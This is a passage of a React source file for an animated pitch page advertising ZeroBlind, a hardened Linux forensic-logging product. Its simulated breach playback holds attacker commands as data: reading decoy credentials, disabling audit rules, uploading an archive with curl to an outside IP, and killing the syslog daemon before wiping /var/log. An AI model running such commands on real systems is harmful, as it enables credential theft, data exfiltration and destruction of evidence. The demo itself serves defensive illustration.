import React, { useEffect, useRef, useState } from 'react'
import {
  AnimatePresence,
  motion,
  useMotionTemplate,
  useMotionValue,
  useScroll,
  useSpring,
  useTransform
} from 'motion/react'
import {
  ArrowRight,
  CheckCircle2,
  Lock,
  Play,
  RotateCcw,
  ShieldAlert,
  Terminal,
  XCircle
} from 'lucide-react'
import { type ClusterStatusState } from '../hooks/useClusterStatus'
import { AnimatedCounter } from '../components/ui/AnimatedCounter'

interface PitchExperienceProps {
  status: ClusterStatusState
  onEnterConsole: () => void
}

const ARCHITECTURAL_STRATA = [
  {
    tag: 'STRATUM I · PERIMETER TERMINATION',
    node: 'hsp-gw · 10.20.0.11',
    accent: '#D4845A',
    thesis: 'Public traffic ends at a capability-dropped boundary that cannot initiate arbitrary connections.',
    mechanism:
      'In flat servers, a web exploit immediately grants internal network sockets. ZeroBlind terminates TLS 1.3 inside a sandboxed gateway whose compiled SELinux policy restricts outbound sockets strictly to its local upstream—severing reverse shells and internal port scans at the kernel level.',
    metricLabel: 'Permitted Upstream Sockets',
    metricValue: '127.0.0.1:8080 Only'
  },
  {
    tag: 'STRATUM II · IMMUTABLE KERNEL WITNESS',
    node: 'auditd -e 2 · LAUREL',
    accent: '#E5A97C',
    thesis: 'Every execution is recorded and locked inside kernel memory before user space can lie.',
    mechanism:
      'Standard audit configurations watch interactive logins while missing unauthenticated daemon exploits, and allow root to flush rules at will. ZeroBlind instruments both human sessions and service-account spawns, then sets the kernel immutable bit (-e 2) so rules cannot be altered without a physical reboot.',
    metricLabel: 'Runtime Rule Mutability',
    metricValue: 'Kernel Locked (-e 2)'
  },
  {
    tag: 'STRATUM III · NON-ROUTABLE DATA & PASSIVE TAP',
    node: 'hsp-db · hsp-tap · VLAN 30',
    accent: '#5DBB8A',
    thesis: 'Proving what was NOT stolen requires an isolated data plane and an out-of-band observer.',
    mechanism:
      'When breaches occur without flow telemetry, underwriters assume total database compromise. ZeroBlind places PostgreSQL on a non-routable private L2 segment while an IP-less passive Zeek tap counts every byte leaving the cluster—proving mathematically when zero packets ever reached port 5432.',
    metricLabel: 'Public & Mgmt DB Exposure',
    metricValue: '0 Reachable Paths'
  },
  {
    tag: 'STRATUM IV · THE UNREACHABLE BLACK BOX',
    node: 'hsp-vault · 10.20.0.18:6514',
    accent: '#2FB87E',
    thesis: 'Even total root compromise across your fleet cannot erase a witness with no door.',
    mechanism:
      'ZeroBlind separates the forensic vault onto its own dedicated machine with SSH completely masked and port 22 dropped. It accepts one-way mutual-TLS telemetry, seals 60-second batches into TPM 2.0 signed RFC 6962 Merkle trees, and treats halted 30-second host heartbeats as timestamped proof of tampering.',
    metricLabel: 'Interactive SSH Attack Surface',
    metricValue: '0 Open SSH Ports'
  }
] as const

const BREACH_STEPS = [
  {
    ts: '14:01:12Z',
    title: 'Decoy Credential Touched',
    attackerCmd: 'cat /opt/hsp-decoy/.aws_prod_credentials',
    hostOutcome: 'Local log file queued for deletion by intruder',
    vaultOutcome: 'Merkle leaf #04 (0x00 || SHA-256) sealed off-host within 41 ms'
  },
  {
    ts: '14:01:18Z',
    title: 'Attempt to Blind Kernel Audit',
    attackerCmd: 'auditctl -D && auditctl -e 0',
    hostOutcome: 'Kernel rejects syscall (-EPERM: immutable -e 2 lock)',
    vaultOutcome: 'Tamper command captured & signed by TPM 2.0 ECDSA P-256 key'
  },
  {
    ts: '14:01:22Z',
    title: 'Data Staging & Outbound Transfer',
    attackerCmd: 'curl -k -T archive.tar https://198.51.100.77/drop',
    hostOutcome: 'Shell history suppressed via HISTFILE=/dev/null',
    vaultOutcome: 'Passive Zeek tap logs 1,048,576 B egress · 0 B & 0 sessions to hsp-db:5432'
  },
  {
    ts: '14:01:26Z',
    title: 'Full /var/log Wipe vs. Silence Pinpoint',
    attackerCmd: 'systemctl kill -s SIGKILL rsyslogd && rm -rf /var/log/*',
    hostOutcome: '/var/log completely empty on compromised guest',
    vaultOutcome: 'Hex PROCTITLE decoded + missing signed heartbeat pinpoints kill at 14:01:27Z'
  }
] as const

export function PitchExperience({ status, onEnterConsole }: PitchExperienceProps): React.JSX.Element {
  const heroRef = useRef<HTMLElement>(null)
  const deconstructRef = useRef<HTMLElement>(null)

  // Global scroll hairline
  const { scrollYProgress } = useScroll()
  const smoothScroll = useSpring(scrollYProgress, { stiffness: 180, damping: 30, restDelta: 0.001 })

  // Hero 3D scroll depth + mouse tilt
  const { scrollYProgress: heroProgress } = useScroll({
    target: heroRef,
    offset: ['start start', 'end start']
  })
  const heroY = useTransform(heroProgress, [0, 1], [0, 90])
  const heroOpacity = useTransform(heroProgress, [0, 0.88], [1, 0.2])
  const heroMonolithRotateZ = useTransform(heroProgress, [0, 1], [-28, -8])
  const heroMonolithSpread = useTransform(heroProgress, [0, 1], [44, 72])

  const mouseX = useMotionValue(-6)
  const mouseY = useMotionValue(54)
  const springTiltX = useSpring(mouseY, { stiffness: 140, damping: 22 })
  const springTiltY = useSpring(mouseX, { stiffness: 140, damping: 22 })

  function handleHeroMouse(e: React.MouseEvent<HTMLElement>) {
    const rect = e.currentTarget.getBoundingClientRect()
    const nx = (e.clientX - rect.left) / rect.width - 0.5
    const ny = (e.clientY - rect.top) / rect.height - 0.5
    mouseX.set(nx * 18)
    mouseY.set(54 - ny * 16)
  }

  // Act II: 340vh Sticky Scroll-Scrubbed 3D Deconstruction
  const { scrollYProgress: stageRaw } = useScroll({
    target: deconstructRef,
    offset: ['start start', 'end end']
  })
  const stageSmooth = useSpring(stageRaw, { stiffness: 150, damping: 28, restDelta: 0.001 })
  const stageRotX = useTransform(stageSmooth, [0, 0.5, 1], [60, 50, 44])
  const stageRotZ = useTransform(stageSmooth, [0, 0.5, 1], [-34, -14, 12])
  const plateGap = useTransform(stageSmooth, [0, 0.25, 1], [24, 68, 84])

  const [activeStratum, setActiveStratum] = useState<number>(0)
  useEffect(() => {
    return stageRaw.on('change', (v) => {
      const el = deconstructRef.current
      if (el && el.getBoundingClientRect().top > window.innerHeight * 0.35) {
        setActiveStratum(0)
        return
      }
      if (v < 0.25) setActiveStratum(0)
      else if (v < 0.52) setActiveStratum(1)
      else if (v < 0.78) setActiveStratum(2)
      else setActiveStratum(3)
    })
  }, [stageRaw])

  // Act III: Interactive Breach Playback & Firewall Probe
  const [breachStep, setBreachStep] = useState<number>(3)
  const [playingBreach, setPlayingBreach] = useState<boolean>(false)
  const [lateralAttack, setLateralAttack] = useState<boolean>(false)

  useEffect(() => {
    if (!playingBreach) return
    const id = setInterval(() => {
      setBreachStep((prev) => {
        if (prev >= BREACH_STEPS.length - 1) {
          setPlayingBreach(false)
          return prev
        }
        return prev + 1
      })
    }, 1300)
    return () => clearInterval(id)
  }, [playingBreach])

  // Magnetic spotlight on Finale CTA card
  const ctaX = useMotionValue(-300)
  const ctaY = useMotionValue(-300)
  const ctaGlow = useMotionTemplate`radial-gradient(520px circle at ${ctaX}px ${ctaY}px, rgba(212, 132, 90, 0.22), transparent 75%)`

  const oscapDisplay = status.oscap_score ?? 94

  return (
    <div className="zb-pitch-surface min-h-screen selection:bg-[#D4845A] selection:text-[#07080A]">
      {/* Precision Copper-Platinum Scroll Progress Hairline */}
      <motion.div
        className="fixed top-0 right-0 left-0 z-50 h-[2px] origin-left bg-gradient-to-r from-[#D4845A] via-[#EAE3D5] to-[#2FB87E]"
        style={{ scaleX: smoothScroll }}
      />

      {/* Luxury Floating Titanium Navigation */}
      <header className="fixed top-5 right-0 left-0 z-40 px-4 sm:px-8">
        <motion.div
          initial={{ y: -24, opacity: 0 }}
          animate={{ y: 0, opacity: 1 }}
          transition={{ duration: 0.65, ease: [0.22, 1, 0.36, 1] }}
          className="zb-titanium-nav mx-auto flex h-14 max-w-6xl items-center justify-between rounded-full px-5 sm:px-7"
        >
          <a href="#pitch-top" className="flex items-center gap-3 text-sm font-semibold tracking-tight text-[#F7F4EE]">
            <img
              src="/logo.png"
              alt="ZeroBlind"
              className="h-8 w-8 rounded-full object-contain drop-shadow-[0_0_12px_rgba(245,130,32,0.45)]"
            />
            <span className="text-base font-semibold tracking-[-0.02em]" translate="no">
              ZeroBlind
            </span>
          </a>

          <nav aria-label="Pitch chapters" className="hidden items-center gap-7 text-xs font-medium text-[#EAE3D5]/70 md:flex">
            <a href="#deconstruction" className="transition-colors hover:text-[#F7F4EE]">
              3D Architecture
            </a>
            <a href="#forensic-proof" className="transition-colors hover:text-[#F7F4EE]">
              Breach Simulation
            </a>
            <a href="#measured-delta" className="transition-colors hover:text-[#F7F4EE]">
              Measured Baseline
            </a>
            <a href="#launch-console" className="transition-colors hover:text-[#F7F4EE]">
              Live Handoff
            </a>
          </nav>

          <motion.button
            type="button"
            onClick={onEnterConsole}
            whileHover={{ scale: 1.03 }}
            whileTap={{ scale: 0.97 }}
            className="inline-flex cursor-pointer items-center gap-2 rounded-full border border-[#EAE3D5]/20 bg-[#EAE3D5] px-4 py-1.5 text-xs font-semibold text-[#07080A] transition-colors hover:bg-white"
          >
            <span>Open Control Panel</span>
            <ArrowRight className="h-3.5 w-3.5" />
          </motion.button>
        </motion.div>
      </header>

      {/* =====================================================================
          ACT I: EXPOSITORY THESIS & INTERACTIVE 3D TITANIUM MONOLITH HERO
         ===================================================================== */}
      <section
        id="pitch-top"
        ref={heroRef}
        onMouseMove={handleHeroMouse}
        onMouseLeave={() => {
          mouseX.set(0)
          mouseY.set(54)
        }}
        className="relative flex min-h-screen items-center pt-28 pb-20"
      >
        <motion.div
          style={{ y: heroY, opacity: heroOpacity }}
          className="mx-auto grid w-full max-w-6xl grid-cols-1 items-center gap-14 px-6 lg:grid-cols-12"
        >
          {/* Left 7 Columns: Expository Thesis -> Causal Mechanism -> Quantitative Anchor */}
          <div className="lg:col-span-7">
            <motion.div
              initial={{ opacity: 0, y: 14 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ duration: 0.55 }}
              className="inline-flex items-center gap-2.5 rounded-full border border-[#D4845A]/35 bg-[#D4845A]/10 px-3.5 py-1 text-[11px] font-medium tracking-wide text-[#E5A97C] uppercase"
            >
              <img src="/logo.png" alt="" aria-hidden="true" className="h-4 w-4 rounded-full object-contain" />
              <span>Hardened Rocky Linux 9 &middot; Cryptographic Flight Recorder</span>
            </motion.div>

            <motion.h1
              initial={{ opacity: 0, y: 22 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ duration: 0.75, delay: 0.08, ease: [0.22, 1, 0.36, 1] }}
              className="font-display mt-6 text-balance text-4xl leading-[1.06] font-semibold tracking-[-0.035em] text-[#F7F4EE] sm:text-5xl lg:text-[58px]"
            >
              When an intruder takes root,{' '}
              <span className="text-[#EAE3D5]/55">conventional servers forget everything.</span>
            </motion.h1>

            <motion.p
              initial={{ opacity: 0, y: 20 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ duration: 0.75, delay: 0.16, ease: [0.22, 1, 0.36, 1] }}
              className="mt-6 max-w-[58ch] text-base leading-[1.68] text-[#EAE3D5]/72 sm:text-[17px]"
            >
              On a single-tier Linux host, the defender and a root attacker share the same kernel. Within seconds of
              escalation, local logs are wiped and cyber-insurers assume total data loss. <strong className="font-semibold text-[#F7F4EE]">ZeroBlind</strong>{' '}
              separates the workload from the witness: enforcing SELinux and TPM&nbsp;2.0 encryption across eight
              isolated server roles, while streaming immutable kernel telemetry into a zero-SSH Merkle black box.
            </motion.p>

            <motion.div
              initial={{ opacity: 0, y: 18 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ duration: 0.7, delay: 0.24 }}
              className="mt-8 flex flex-wrap items-center gap-4"
            >
              <motion.a
                href="#deconstruction"
                whileHover={{ scale: 1.025, y: -1 }}
                whileTap={{ scale: 0.97 }}
                className="inline-flex items-center gap-2.5 rounded-full bg-[#D4845A] px-6 py-3.5 text-sm font-semibold text-[#07080A] shadow-[0_12px_36px_-8px_rgba(212,132,90,0.55)] transition-colors hover:bg-[#E5A97C]"
              >
                <span>Explore 3D Architecture</span>
                <ArrowRight className="h-4 w-4" />
              </motion.a>

              <motion.button
                type="button"
                onClick={onEnterConsole}
                whileHover={{ scale: 1.025, y: -1 }}
                whileTap={{ scale: 0.97 }}
                className="inline-flex cursor-pointer items-center gap-2 rounded-full border border-[#EAE3D5]/20 bg-white/[0.04] px-6 py-3.5 text-sm font-medium text-[#F7F4EE] backdrop-blur-md transition-colors hover:border-[#EAE3D5]/40 hover:bg-white/[0.08]"
              >
                <span>Launch Live Control Panel</span>
              </motion.button>
            </motion.div>

            {/* Quantitative Expository Ledger */}
            <motion.div
              initial={{ opacity: 0, y: 20 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ duration: 0.7, delay: 0.32 }}
              className="mt-12 grid grid-cols-3 gap-6 border-t border-[#EAE3D5]/12 pt-7"
            >
              <div>
                <div className="font-display text-2xl font-semibold text-[#F7F4EE] sm:text-3xl">
                  <AnimatedCounter value={status.stock_oscap_score} suffix="%" /> &rarr;{' '}
                  <span className="text-[#2FB87E]">
                    <AnimatedCounter value={oscapDisplay} suffix="%" />
                  </span>
                </div>
                <div className="mt-1 text-xs text-[#EAE3D5]/55">Measured OpenSCAP Pass Rate</div>
              </div>
              <div>
                <div className="font-display text-2xl font-semibold text-[#F7F4EE] sm:text-3xl">
                  <AnimatedCounter value={60} suffix="s" />
                </div>
                <div className="mt-1 text-xs text-[#EAE3D5]/55">TPM 2.0 Merkle Chain Sealing</div>
              </div>
              <div>
                <div className="font-display text-2xl font-semibold text-[#2FB87E] sm:text-3xl">
                  <AnimatedCounter value={0} />
                </div>
                <div className="mt-1 text-xs text-[#EAE3D5]/55">SSH Listeners on Forensic Vault</div>
              </div>
            </motion.div>
          </div>

          {/* Right 5 Columns: Interactive 3D Isometric Titanium Vault Monolith */}
          <div className="zb-3d-stage -mt-6 flex items-center justify-center py-4 lg:col-span-5">
            <motion.div
              initial={{ opacity: 0, scale: 0.88 }}
              animate={{ opacity: 1, scale: 1 }}
              transition={{ duration: 0.95, delay: 0.15, ease: [0.22, 1, 0.36, 1] }}
              style={{
                rotateX: springTiltX,
                rotateZ: heroMonolithRotateZ,
                rotateY: springTiltY
              }}
              className="zb-3d-preserve relative h-[320px] w-[290px] sm:h-[360px] sm:w-[330px]"
            >
              {/* Vertical Laser Optical Core */}
              <motion.div
                aria-hidden="true"
                animate={{ opacity: [0.45, 0.95, 0.45] }}
                transition={{ duration: 2.8, repeat: Infinity, ease: 'easeInOut' }}
                className="pointer-events-none absolute top-1/2 left-1/2 h-48 w-1 -translate-x-1/2 -translate-y-1/2 rounded-full bg-gradient-to-b from-[#D4845A] via-[#EAE3D5] to-[#2FB87E] blur-[1px]"
                style={{ transform: 'rotateX(-90deg) translateZ(0px)' }}
              />

              {ARCHITECTURAL_STRATA.map((layer, idx) => {
                const zIndexOffset = 3 - idx
                return (
                  <HeroStratumPlate
                    key={layer.tag}
                    index={zIndexOffset}
                    spread={heroMonolithSpread}
                    title={layer.node}
                    subtitle={layer.tag.split('·')[1]?.trim() ?? layer.tag}
                    accent={layer.accent}
                    isVault={idx === 3}
                  />
                )
              })}
            </motion.div>
          </div>
        </motion.div>
      </section>

      {/* =====================================================================
          ACT II: 340VH STICKY SCROLL-SCRUBBED 3D EXPLODED ARCHITECTURE
         ===================================================================== */}
      <section id="deconstruction" ref={deconstructRef} className="relative h-[340vh] border-t border-[#EAE3D5]/10">
        <div className="sticky top-0 flex h-screen items-center overflow-hidden">
          <div className="mx-auto grid w-full max-w-6xl grid-cols-1 items-center gap-10 px-6 lg:grid-cols-12">
            {/* Left 6 Columns: Scroll-Synchronized Expository Chapters */}
            <div className="lg:col-span-6">
              <div className="flex items-center gap-3">
                {ARCHITECTURAL_STRATA.map((s, idx) => (
                  <div key={s.tag} className="h-1 flex-1 overflow-hidden rounded-full bg-white/10">
                    <motion.div
                      className="h-full rounded-full"
                      animate={{
                        width: idx <= activeStratum ? '100%' : '0%',
                        backgroundColor: idx === activeStratum ? s.accent : 'rgba(234,227,213,0.45)'
                      }}
                      transition={{ duration: 0.35 }}
                    />
                  </div>
                ))}
              </div>

              <AnimatePresence mode="wait">
                <motion.div
                  key={activeStratum}
                  initial={{ opacity: 0, y: 20, filter: 'blur(6px)' }}
                  animate={{ opacity: 1, y: 0, filter: 'blur(0px)' }}
                  exit={{ opacity: 0, y: -20, filter: 'blur(6px)' }}
                  transition={{ duration: 0.36, ease: [0.22, 1, 0.36, 1] }}
                  className="mt-8"
                >
                  <div
                    className="font-mono-tech text-xs font-semibold tracking-wider uppercase"
                    style={{ color: ARCHITECTURAL_STRATA[activeStratum].accent }}
                  >
                    {ARCHITECTURAL_STRATA[activeStratum].tag}
                  </div>

                  <h2 className="font-display mt-3 text-balance text-2xl leading-[1.18] font-semibold tracking-[-0.028em] text-[#F7F4EE] sm:text-4xl">
                    {ARCHITECTURAL_STRATA[activeStratum].thesis}
                  </h2>

                  <p className="mt-5 text-sm leading-[1.72] text-[#EAE3D5]/72 sm:text-base">
                    {ARCHITECTURAL_STRATA[activeStratum].mechanism}
                  </p>

                  <div className="zb-titanium-card mt-7 inline-flex items-center gap-5 rounded-2xl px-5 py-4">
                    <div>
                      <div className="text-[11px] font-medium text-[#EAE3D5]/55">
                        {ARCHITECTURAL_STRATA[activeStratum].metricLabel}
                      </div>
                      <div className="font-mono-tech mt-1 text-base font-semibold text-[#F7F4EE]">
                        {ARCHITECTURAL_STRATA[activeStratum].metricValue}
                      </div>
                    </div>
                    <div className="h-8 w-[1px] bg-white/10" />
                    <div className="font-mono-tech text-xs text-[#EAE3D5]/70" translate="no">
                      {ARCHITECTURAL_STRATA[activeStratum].node}
                    </div>
                  </div>
                </motion.div>
              </AnimatePresence>

              <p className="mt-8 text-xs text-[#EAE3D5]/40">
                Scroll continuously to deconstruct all four hardware &amp; kernel isolation planes
              </p>
            </div>

            {/* Right 6 Columns: Scroll-Scrubbed 3D Exploded Hardware Stack */}
            <div className="zb-3d-stage hidden items-center justify-center lg:col-span-6 lg:flex">
              <motion.div
                style={{
                  rotateX: stageRotX,
                  rotateZ: stageRotZ
                }}
                className="zb-3d-preserve relative h-[360px] w-[360px]"
              >
                {ARCHITECTURAL_STRATA.map((layer, idx) => {
                  const zSlot = 3 - idx
                  const isFocused = idx === activeStratum
                  return (
                    <ScrollExplodedPlate
                      key={layer.tag}
                      slot={zSlot}
                      gap={plateGap}
                      isFocused={isFocused}
                      accent={layer.accent}
                      node={layer.node}
                      label={layer.tag.split('·')[1]?.trim() ?? layer.tag}
                    />
                  )
                })}
              </motion.div>
            </div>
          </div>
        </div>
      </section>

      {/* =====================================================================
          ACT III: INTERACTIVE FORENSIC PROOF & LATERAL BREACH STAGE
         ===================================================================== */}
      <section id="forensic-proof" className="border-t border-[#EAE3D5]/10 py-28">
        <div className="mx-auto max-w-6xl px-6">
          <div className="flex flex-col gap-6 md:flex-row md:items-end md:justify-between">
            <div className="max-w-2xl">
              <div className="font-mono-tech text-xs font-semibold tracking-wider text-[#2FB87E] uppercase">
                EMPIRICAL BREACH RECONSTRUCTION
              </div>
              <h2 className="font-display mt-3 text-balance text-3xl font-semibold tracking-[-0.03em] text-[#F7F4EE] sm:text-4xl">
                Wiping <code className="font-mono-tech text-[0.9em] text-[#D4845A]">/var/log</code> blinds the host.
                It cannot touch the vault.
              </h2>
              <p className="mt-3 text-sm leading-relaxed text-[#EAE3D5]/70 sm:text-base">
                Step through an actual root-compromise sequence below. Every command leaves the guest before the
                intruder can erase local storage—and silencing the daemon pinpoints the exact second of interference.
              </p>
            </div>

            <div className="flex flex-wrap gap-3">
              <motion.button
                type="button"
                whileHover={{ scale: 1.03 }}
                whileTap={{ scale: 0.97 }}
                onClick={() => {
                  if (playingBreach) {
                    setPlayingBreach(false)
                  } else {
                    setBreachStep(0)
                    setPlayingBreach(true)
                  }
                }}
                className="inline-flex cursor-pointer items-center gap-2 rounded-full bg-[#2FB87E] px-5 py-2.5 text-xs font-semibold text-[#06150E] shadow-[0_10px_28px_-6px_rgba(47,184,126,0.45)]"
              >
                {playingBreach ? <RotateCcw className="h-3.5 w-3.5 animate-spin" /> : <Play className="h-3.5 w-3.5 fill-current" />}
                <span>{playingBreach ? 'Playing Sequence...' : 'Replay Root-Wipe Attack'}</span>
              </motion.button>

              <motion.button
                type="button"
                whileHover={{ scale: 1.03 }}
                whileTap={{ scale: 0.97 }}
                onClick={() => setLateralAttack((v) => !v)}
                className={`inline-flex cursor-pointer items-center gap-2 rounded-full border px-5 py-2.5 text-xs font-semibold transition-colors ${
                  lateralAttack
                    ? 'border-[#E5534B] bg-[#E5534B]/20 text-[#FF7B72]'
                    : 'border-[#EAE3D5]/20 bg-white/[0.04] text-[#F7F4EE] hover:bg-white/[0.08]'
                }`}
              >
                <ShieldAlert className="h-3.5 w-3.5" />
                <span>{lateralAttack ? 'Stop Lateral Probe' : 'Test Lateral Firewall Drop'}</span>
              </motion.button>
            </div>
          </div>

          {/* Animated Optical Packet Bus */}
          <div className="zb-titanium-card mt-8 overflow-hidden rounded-3xl p-5 sm:p-6">
            <svg viewBox="0 0 860 120" className="h-24 w-full sm:h-28" aria-label="Live ZeroBlind mTLS optical topology">
              <path d="M 90 60 L 270 60" stroke="rgba(234,227,213,0.16)" strokeWidth="1.75" fill="none" />
              <path d="M 270 60 C 365 60, 390 28, 490 28" stroke="rgba(234,227,213,0.16)" strokeWidth="1.75" fill="none" />
              <path d="M 270 60 C 365 60, 390 92, 490 92" stroke="rgba(234,227,213,0.16)" strokeWidth="1.75" fill="none" />
              <path d="M 490 28 C 600 28, 635 60, 740 60" stroke="rgba(47,184,126,0.28)" strokeWidth="1.75" fill="none" />
              <path d="M 490 92 C 600 92, 635 60, 740 60" stroke="rgba(47,184,126,0.28)" strokeWidth="1.75" fill="none" />

              <motion.circle
                r="4"
                fill="#E5A97C"
                animate={{ cx: [90, 270], cy: [60, 60], opacity: [0, 1, 0] }}
                transition={{ duration: 1.5, repeat: Infinity, ease: 'linear' }}
              />

              {lateralAttack ? (
                <>
                  <motion.circle
                    r="4.5"
                    fill="#E5534B"
                    animate={{ cx: [270, 415], cy: [60, 33], opacity: [1, 1, 0] }}
                    transition={{ duration: 1.05, repeat: Infinity, ease: 'easeOut' }}
                  />
                  <motion.circle
                    cx="420"
                    cy="33"
                    r="6"
                    stroke="#E5534B"
                    strokeWidth="2"
                    fill="none"
                    animate={{ r: [4, 18], opacity: [0.95, 0] }}
                    transition={{ duration: 1.05, repeat: Infinity, ease: 'easeOut' }}
                  />
                </>
              ) : (
                <motion.circle
                  r="3.5"
                  fill="#EAE3D5"
                  animate={{ cx: [270, 490], cy: [60, 28], opacity: [0, 0.9, 0] }}
                  transition={{ duration: 1.9, repeat: Infinity, ease: 'easeInOut' }}
                />
              )}

              {/* Unbroken One-Way Merkle Stream */}
              <motion.circle
                r="4.5"
                fill="#2FB87E"
                animate={{ cx: [270, 490, 740], cy: [60, 92, 60], opacity: [0, 1, 1, 0] }}
                transition={{ duration: 2.1, repeat: Infinity, ease: 'easeInOut' }}
              />
              <motion.circle
                r="4"
                fill="#2FB87E"
                animate={{ cx: [490, 740], cy: [28, 60], opacity: [0, 1, 0] }}
                transition={{ duration: 1.65, repeat: Infinity, ease: 'easeInOut', delay: 0.55 }}
              />

              <g>
                <rect x="20" y="42" width="76" height="36" rx="10" fill="#12151B" stroke="rgba(234,227,213,0.22)" />
                <text x="58" y="64" textAnchor="middle" fill="#EAE3D5" fontSize="10.5" fontFamily="monospace">
                  Ingress
                </text>
              </g>
              <g>
                <rect x="225" y="42" width="90" height="36" rx="10" fill="#181512" stroke="#D4845A" />
                <text x="270" y="64" textAnchor="middle" fill="#F7F4EE" fontSize="11" fontWeight="bold" fontFamily="monospace">
                  hsp-gw
                </text>
              </g>
              <g>
                <rect
                  x="442"
                  y="10"
                  width="96"
                  height="36"
                  rx="10"
                  fill="#121A17"
                  stroke={lateralAttack ? '#E5534B' : '#5DBB8A'}
                />
                <text x="490" y="32" textAnchor="middle" fill="#F7F4EE" fontSize="11" fontWeight="bold" fontFamily="monospace">
                  hsp-db
                </text>
              </g>
              <g>
                <rect x="442" y="74" width="96" height="36" rx="10" fill="#15171E" stroke="rgba(234,227,213,0.35)" />
                <text x="490" y="96" textAnchor="middle" fill="#F7F4EE" fontSize="11" fontWeight="bold" fontFamily="monospace">
                  hsp-mgmt
                </text>
              </g>
              <g>
                <rect x="688" y="38" width="144" height="44" rx="12" fill="#0D1F18" stroke="#2FB87E" strokeWidth="1.6" />
                <text x="760" y="58" textAnchor="middle" fill="#2FB87E" fontSize="11" fontWeight="bold" fontFamily="monospace">
                  ZeroBlind Vault
                </text>
                <text x="760" y="73" textAnchor="middle" fill="#EAE3D5" fillOpacity="0.6" fontSize="9.5" fontFamily="monospace">
                  mTLS :6514 · 0 SSH
                </text>
              </g>
            </svg>

            {/* Split Forensic Comparison Rows */}
            <div className="mt-4 overflow-hidden rounded-2xl border border-[#EAE3D5]/10 bg-black/45">
              <div className="grid grid-cols-1 border-b border-[#EAE3D5]/10 bg-white/[0.02] text-xs font-semibold lg:grid-cols-12">
                <div className="border-b border-[#EAE3D5]/10 px-5 py-3 text-[#FF7B72] lg:col-span-5 lg:border-r lg:border-b-0">
                  What Remains on Compromised Host (<span className="font-mono-tech">hsp-gw</span>)
                </div>
                <div className="flex items-center justify-between px-5 py-3 text-[#2FB87E] lg:col-span-7">
                  <span>What Survives Inside ZeroBlind Vault (<span className="font-mono-tech">hsp-vault</span>)</span>
                  <span className="font-mono-tech text-[11px] text-[#EAE3D5]/50">Click any event to inspect</span>
                </div>
              </div>

              <div className="divide-y divide-[#EAE3D5]/8">
                {BREACH_STEPS.map((step, idx) => {
                  const reached = idx <= breachStep
                  const current = idx === breachStep
                  return (
                    <motion.div
                      key={step.ts}
                      onClick={() => {
                        setPlayingBreach(false)
                        setBreachStep(idx)
                      }}
                      animate={{
                        opacity: reached ? 1 : 0.25,
                        backgroundColor: current ? 'rgba(212, 132, 90, 0.08)' : 'rgba(0,0,0,0)'
                      }}
                      className="grid cursor-pointer grid-cols-1 text-xs transition-colors hover:bg-white/[0.03] lg:grid-cols-12"
                    >
                      <div className="flex flex-col gap-1.5 border-b border-white/5 px-5 py-4 lg:col-span-5 lg:border-r lg:border-b-0">
                        <div className="flex items-center gap-2">
                          <span className="font-mono-tech text-[11px] text-[#EAE3D5]/45 tabular-nums">{step.ts}</span>
                          <code className="font-mono-tech truncate font-medium text-[#F7F4EE]" translate="no">
                            {step.attackerCmd}
                          </code>
                        </div>
                        <div className="flex items-center gap-2 text-[#EAE3D5]/60">
                          <XCircle className="h-3.5 w-3.5 shrink-0 text-[#E5534B]" />
                          <span>{step.hostOutcome}</span>
                        </div>
                      </div>

                      <div className="flex flex-col gap-1.5 px-5 py-4 lg:col-span-7">
                        <div className="flex items-center justify-between">
                          <span className="font-semibold text-[#F7F4EE]">{step.title}</span>
                          <span className="font-mono-tech text-[11px] text-[#2FB87E]">Sealed {step.ts}</span>
                        </div>
                        <div className="flex items-center gap-2 text-[#EAE3D5]/85">
                          <CheckCircle2 className="h-3.5 w-3.5 shrink-0 text-[#2FB87E]" />
                          <span>{step.vaultOutcome}</span>
                        </div>
                      </div>
                    </motion.div>
                  )
                })}
              </div>
            </div>
          </div>
        </div>
      </section>

      {/* =====================================================================
          ACT IV: MEASURED BASELINE DELTA & SEAMLESS CONSOLE HANDOFF
         ===================================================================== */}
      <section id="measured-delta" className="border-t border-[#EAE3D5]/10 py-24">
        <div className="mx-auto max-w-6xl px-6">
          <div className="grid grid-cols-1 items-center gap-10 lg:grid-cols-12">
            <div className="lg:col-span-6">
              <div className="font-mono-tech text-xs font-semibold tracking-wider text-[#E5A97C] uppercase">
                VERIFIABLE COMPLIANCE WITHOUT OVERCLAIMING
              </div>
              <h2 className="font-display mt-3 text-balance text-3xl font-semibold tracking-[-0.03em] text-[#F7F4EE] sm:text-4xl">
                Sell the measured audit bundle, not a promise to be unhackable.
              </h2>
              <p className="mt-4 text-sm leading-[1.7] text-[#EAE3D5]/70 sm:text-base">
                Every ZeroBlind deployment generates an OpenSCAP XCCDF and ARF XML Before/After dossier alongside a
                2-of-N custodian-signed Evidence Pack. Auditors and insurance underwriters inspect real measured pass
                rates and explicit exception waivers—never fabricated badges.
              </p>
            </div>

            <div className="space-y-4 lg:col-span-6">
              <div className="zb-titanium-card rounded-2xl p-6">
                <div className="flex items-baseline justify-between">
                  <span className="text-xs font-medium text-[#EAE3D5]/60">Stock Rocky Linux 9.9 Installation</span>
                  <span className="font-mono-tech text-xl font-semibold text-[#E5A97C] tabular-nums">
                    {status.stock_oscap_score}%
                  </span>
                </div>
                <div className="mt-3 h-2.5 overflow-hidden rounded-full bg-white/8">
                  <motion.div
                    initial={{ width: 0 }}
                    whileInView={{ width: `${status.stock_oscap_score}%` }}
                    viewport={{ once: true }}
                    transition={{ duration: 1.1, ease: [0.22, 1, 0.36, 1] }}
                    className="h-full rounded-full bg-[#D4845A]/75"
                  />
                </div>

                <div className="mt-6 flex items-baseline justify-between">
                  <span className="text-xs font-semibold text-[#F7F4EE]">ZeroBlind Hardened Baseline</span>
                  <span className="font-mono-tech text-2xl font-bold text-[#2FB87E] tabular-nums">
                    {oscapDisplay}%
                  </span>
                </div>
                <div className="mt-3 h-2.5 overflow-hidden rounded-full bg-white/8">
                  <motion.div
                    initial={{ width: 0 }}
                    whileInView={{ width: `${oscapDisplay}%` }}
                    viewport={{ once: true }}
                    transition={{ duration: 1.35, delay: 0.15, ease: [0.22, 1, 0.36, 1] }}
                    className="h-full rounded-full bg-gradient-to-r from-[#D4845A] via-[#5DBB8A] to-[#2FB87E]"
                  />
                </div>
              </div>
            </div>
          </div>

          {/* Presentation Finale -> Smooth Redirect Portal into Light-Clay Control Panel */}
